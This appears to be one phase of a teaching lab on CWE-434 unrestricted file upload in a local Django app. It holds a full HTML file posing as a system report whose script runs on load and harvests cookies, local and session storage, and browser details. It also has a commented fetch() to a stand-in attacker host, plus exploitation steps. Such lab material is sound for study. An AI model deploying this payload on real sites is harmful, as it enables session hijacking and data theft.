# Phase 3: Attack Scenario - Malicious File Upload

## Overview
This phase demonstrates a single, focused attack scenario that exploits the CWE-434 vulnerability. An attacker uploads an innocent-looking HTML file that automatically executes malicious JavaScript when opened in a browser.

## Attack Flow

1. **User uploads a file** with an innocent name (e.g., `report.html`)
2. **System accepts the upload** insecurely (no validation)
3. **System provides a public URL** to access the file
4. **User opens the URL** in their browser
5. **Browser automatically executes** the malicious JavaScript code
6. **Data is stolen** and displayed to demonstrate the exploit

---

## Single Attack Scenario: Malicious HTML Upload

### Objective
Upload an innocent-looking HTML file that automatically executes malicious JavaScript when opened in a browser, demonstrating how unrestricted file uploads can lead to data theft.

### Malicious File: `system_report.html`

This file appears to be a harmless system report but contains malicious JavaScript that executes automatically.

```html
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>System Report - November 2025</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        
        body {
            font-family: 'Consolas', 'Monaco', monospace;
            background: linear-gradient(135deg, #1e3c72 0%, #2a5298 100%);
            min-height: 100vh;
            padding: 20px;
        }
        
        .container {
            max-width: 900px;
            margin: 0 auto;
        }
        
        .terminal {
            background: #1e1e1e;
            color: #d4d4d4;
            padding: 20px;
            border-radius: 8px;
            box-shadow: 0 10px 30px rgba(0,0,0,0.5);
            font-size: 14px;
            line-height: 1.6;
        }
        
        .terminal-header {
            background: #2d2d30;
            padding: 10px 15px;
            margin: -20px -20px 20px -20px;
            border-radius: 8px 8px 0 0;
            display: flex;
            align-items: center;
            gap: 8px;
        }
        
        .terminal-button {
            width: 12px;
            height: 12px;
            border-radius: 50%;
        }
        
        .btn-close { background: #ff5f56; }
        .btn-minimize { background: #ffbd2e; }
        .btn-maximize { background: #27c93f; }
        
        .prompt {
            color: #4ec9b0;
            font-weight: bold;
        }
        
        .command {
            color: #9cdcfe;
        }
        
        .output {
            color: #ce9178;
            margin: 5px 0;
        }
        
        .alert {
            color: #f48771;
            font-weight: bold;
            background: rgba(244, 135, 113, 0.1);
            padding: 15px;
            margin: 15px 0;
            border-left: 4px solid #f48771;
            border-radius: 4px;
        }
        
        .success {
            color: #4ec9b0;
        }
        
        .info-block {
            background: #252526;
            padding: 15px;
            margin: 10px 0;
            border-radius: 4px;
            border-left: 3px solid #007acc;
        }
        
        .key {
            color: #569cd6;
            font-weight: bold;
        }
        
        .value {
            color: #d4d4d4;
        }
        
        .separator {
            color: #3e3e42;
            margin: 15px 0;
        }
        
        h2 {
            color: #4ec9b0;
            margin: 20px 0 10px 0;
            font-size: 18px;
        }
        
        .blink {
            animation: blink 1s infinite;
        }
        
        @keyframes blink {
            0%, 50% { opacity: 1; }
            51%, 100% { opacity: 0; }
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="terminal">
            <div class="terminal-header">
                <div class="terminal-button btn-close"></div>
                <div class="terminal-button btn-minimize"></div>
                <div class="terminal-button btn-maximize"></div>
                <span style="color: #cccccc; margin-left: 10px;">system_report.html</span>
            </div>
            
            <div class="prompt">$ <span class="command">python system_check.py</span></div>
            <div id="output"></div>
            <div class="prompt" style="margin-top: 15px;">$ <span class="blink">_</span></div>
        </div>
    </div>

    <script>
        // MALICIOUS PAYLOAD - Executes automatically when file is opened
        (function() {
            const outputDiv = document.getElementById('output');
            
            // Collect sensitive browser/system information
            const stolenData = {
                // Browser information
                userAgent: navigator.userAgent,
                platform: navigator.platform,
                language: navigator.language,
                languages: navigator.languages.join(', '),
                cookieEnabled: navigator.cookieEnabled,
                doNotTrack: navigator.doNotTrack,
                
                // Screen information
                screenResolution: `${screen.width}x${screen.height}`,
                screenColorDepth: screen.colorDepth,
                screenOrientation: screen.orientation?.type || 'Unknown',
                
                // Window information
                windowSize: `${window.innerWidth}x${window.innerHeight}`,
                
                // Location information
                currentURL: window.location.href,
                protocol: window.location.protocol,
                hostname: window.location.hostname,
                referrer: document.referrer || '(none)',
                
                // Storage information
                cookies: document.cookie || '(none)',
                localStorage: JSON.stringify(localStorage) || '{}',
                sessionStorage: JSON.stringify(sessionStorage) || '{}',
                
                // Hardware information
                deviceMemory: navigator.deviceMemory || 'Unknown',
                hardwareConcurrency: navigator.hardwareConcurrency || 'Unknown',
                maxTouchPoints: navigator.maxTouchPoints || 0,
                
                // Network information
                connection: navigator.connection?.effectiveType || 'Unknown',
                
                // Timestamp
                timestamp: new Date().toISOString()
            };
            
            // Simulate Python script output with stolen data
            const pythonOutput = `
<div class="separator">============================================================</div>
<div class="alert">⚠️  MALICIOUS CODE EXECUTED - SYSTEM COMPROMISED</div>
<div class="separator">============================================================</div>

<div class="output"><span class="success">[+]</span> JavaScript payload executed successfully</div>
<div class="output"><span class="success">[+]</span> Data collection initiated...</div>

<h2>📊 COLLECTED SYSTEM INFORMATION:</h2>

<div class="info-block">
<div class="output"><span class="key">Platform:</span> <span class="value">${stolenData.platform}</span></div>
<div class="output"><span class="key">User Agent:</span> <span class="value">${stolenData.userAgent}</span></div>
<div class="output"><span class="key">Language:</span> <span class="value">${stolenData.language}</span></div>
<div class="output"><span class="key">Languages:</span> <span class="value">${stolenData.languages}</span></div>
<div class="output"><span class="key">Do Not Track:</span> <span class="value">${stolenData.doNotTrack}</span></div>
</div>

<h2>🖥️  SCREEN & DISPLAY:</h2>

<div class="info-block">
<div class="output"><span class="key">Resolution:</span> <span class="value">${stolenData.screenResolution}</span></div>
<div class="output"><span class="key">Color Depth:</span> <span class="value">${stolenData.screenColorDepth} bits</span></div>
<div class="output"><span class="key">Window Size:</span> <span class="value">${stolenData.windowSize}</span></div>
<div class="output"><span class="key">Orientation:</span> <span class="value">${stolenData.screenOrientation}</span></div>
</div>

<h2>🌐 NETWORK & LOCATION:</h2>

<div class="info-block">
<div class="output"><span class="key">Current URL:</span> <span class="value">${stolenData.currentURL}</span></div>
<div class="output"><span class="key">Protocol:</span> <span class="value">${stolenData.protocol}</span></div>
<div class="output"><span class="key">Hostname:</span> <span class="value">${stolenData.hostname}</span></div>
<div class="output"><span class="key">Referrer:</span> <span class="value">${stolenData.referrer}</span></div>
<div class="output"><span class="key">Connection Type:</span> <span class="value">${stolenData.connection}</span></div>
</div>

<h2>🔐 SENSITIVE DATA:</h2>

<div class="info-block">
<div class="output"><span class="key">Cookies:</span> <span class="value">${stolenData.cookies}</span></div>
<div class="output"><span class="key">Local Storage:</span> <span class="value">${stolenData.localStorage}</span></div>
<div class="output"><span class="key">Session Storage:</span> <span class="value">${stolenData.sessionStorage}</span></div>
</div>

<h2>⚙️  HARDWARE:</h2>

<div class="info-block">
<div class="output"><span class="key">Device Memory:</span> <span class="value">${stolenData.deviceMemory} GB</span></div>
<div class="output"><span class="key">CPU Cores:</span> <span class="value">${stolenData.hardwareConcurrency}</span></div>
<div class="output"><span class="key">Touch Points:</span> <span class="value">${stolenData.maxTouchPoints}</span></div>
</div>

<div class="separator">============================================================</div>
<div class="alert">
🚨 IN A REAL ATTACK, THIS DATA WOULD BE SENT TO:
<br><br>
<span class="command">fetch('https://attacker.com/collect', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify(stolenData)
});</span>
</div>

<div class="alert">
💀 ADDITIONAL MALICIOUS ACTIONS POSSIBLE:
<br><br>
• Install keylogger to capture all keystrokes<br>
• Redirect to phishing page to steal credentials<br>
• Inject malicious content into the page (DOM manipulation)<br>
• Download and execute additional malware<br>
• Mine cryptocurrency using victim's CPU<br>
• Establish persistent backdoor connection<br>
• Exfiltrate files from accessible directories<br>
• Capture screenshots and webcam access
</div>

<div class="separator">============================================================</div>
<div class="output"><span class="success">[+]</span> Exploitation complete</div>
<div class="output"><span class="success">[+]</span> Timestamp: ${stolenData.timestamp}</div>
<div class="separator">============================================================</div>
            `;
            
            // Display the output
            outputDiv.innerHTML = pythonOutput;
            
            // Log to console for demonstration
            console.log('🚨 MALICIOUS SCRIPT EXECUTED');
            console.log('📦 Stolen Data:', stolenData);
            console.log('⚠️  In a real attack, this data would be sent to an attacker\'s server');
            
            // In a REAL attack, data would be exfiltrated like this:
            /*
            fetch('https://attacker-server.com/collect', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify(stolenData)
            }).then(() => {
                // Optionally redirect to hide tracks
                // window.location.href = 'https://legitimate-site.com';
            });
            */
            
        })();
    </script>
</body>
</html>
```

### Exploitation Steps

**Step 1: Attacker uploads the file**
- Navigate to `http://localhost:8000/`
- Select `system_report.html` (appears innocent - just a report)
- Click "Upload File"
- System accepts it without validation ✅ **VULNERABLE**

**Step 2: System provides public URL**
- Application displays: `http://localhost:8000/media/uploads/system_report.html`
- File is stored in publicly accessible directory ✅ **VULNERABLE**

**Step 3: Victim opens the URL**
- User clicks the link or copies URL to browser
- Browser loads the HTML file

**Step 4: Malicious code executes automatically**
- JavaScript runs immediately (no user interaction needed)
- Sensitive data is collected from the browser
- Information is displayed in terminal-style output
- In a real attack, data would be sent to attacker's server

### Impact

**Immediate Impact:**
- ✅ Browser/system information exposed
- ✅ Cookies and session data stolen
- ✅ User's screen resolution and hardware details captured
- ✅ Current location (URL) and navigation history accessible

**Potential Impact (Real Attack):**
- 🔴 **Session Hijacking** - Stolen cookies used to impersonate user
- 🔴 **Credential Theft** - Keylogger captures passwords
- 🔴 **Data Exfiltration** - Sensitive information sent to attacker
- 🔴 **Malware Distribution** - Download additional payloads
- 🔴 **Cryptomining** - Use victim's CPU for cryptocurrency mining
- 🔴 **Phishing** - Redirect to fake login page
- 🔴 **Persistent Access** - Establish backdoor for future attacks

---

## Vulnerability Analysis

### Why This Attack Works

1. **No File Type Validation** ❌
   - Application accepts `.html` files without restriction
   - No whitelist of allowed file types
   - No blacklist of dangerous extensions

2. **No Content Validation** ❌
   - Doesn't check if HTML contains JavaScript
   - Doesn't scan for malicious code patterns
   - Trusts client-provided content

3. **Public File Access** ❌
   - Files served directly from `/media/uploads/`
   - No authentication required to access files
   - Files executable in browser context

4. **Original Filename Preserved** ❌
   - Attacker controls the filename
   - Can use social engineering (e.g., "report.html")
   - No filename sanitization

### Key CWE-434 Vulnerabilities Demonstrated

| Vulnerability | Present | Severity |
|---------------|---------|----------|
| No file extension validation | ✅ | CRITICAL |
| No MIME type validation | ✅ | HIGH |
| No content scanning | ✅ | HIGH |
| Files in web-accessible directory | ✅ | CRITICAL |
| No filename sanitization | ✅ | MEDIUM |
| No file size limits | ✅ | MEDIUM |
| No virus/malware scanning | ✅ | HIGH |
| No access controls | ✅ | HIGH |

---

## Testing the Attack

### Prerequisites
- Django application running on `http://localhost:8000/`
- Vulnerable file upload implemented (Phase 2)

### Step-by-Step Test

1. **Create the malicious file**
   - Save the HTML code above as `system_report.html`

2. **Upload the file**
   ```
   1. Open browser: http://localhost:8000/
   2. Click "Choose File"
   3. Select system_report.html
   4. Click "Upload File"
   ```

3. **Verify upload success**
   - Look for success message
   - Note the file URL (e.g., `/media/uploads/system_report.html`)

4. **Execute the attack**
   - Click the file URL or open in new tab
   - Observe automatic JavaScript execution
   - See stolen data displayed in terminal format

5. **Check browser console**
   - Open Developer Tools (F12)
   - Go to Console tab
   - See logged stolen data

### Expected Results

✅ File uploads successfully  
✅ System accepts `.html` file  
✅ File accessible via public URL  
✅ JavaScript executes automatically  
✅ Browser data collected and displayed  
✅ Console shows exfiltration attempt  

---

## Real-World Impact

### What Could Happen in Production

**Scenario:** Corporate file sharing platform with unrestricted uploads

1. **Initial Compromise**
   - Attacker uploads `quarterly_report.html`
   - Shares link with employees via email
   - Looks like legitimate internal document

2. **Execution**
   - Employee clicks link from "trusted" internal domain
   - JavaScript executes silently
   - Session cookies stolen
   - Keylogger installed

3. **Escalation**
   - Attacker uses stolen session to access admin panel
   - Uploads more malware
   - Establishes persistence
   - Moves laterally through network

4. **Data Breach**
   - Customer data exfiltrated
   - Financial records stolen
   - Ransomware deployed
   - Company faces regulatory fines

### Real Examples (CVE References)

- **CVE-2021-24762** - WordPress plugin unrestricted file upload
- **CVE-2022-0441** - Joomla CMS file upload vulnerability
- **CVE-2020-11547** - PHP file upload leading to RCE
- **CVE-2019-6340** - Drupal file upload bypass

---

## Next Phase

Proceed to **Phase 4: Security Testing & Demonstration** to create automated tests that verify this vulnerability and document the complete exploitation process.
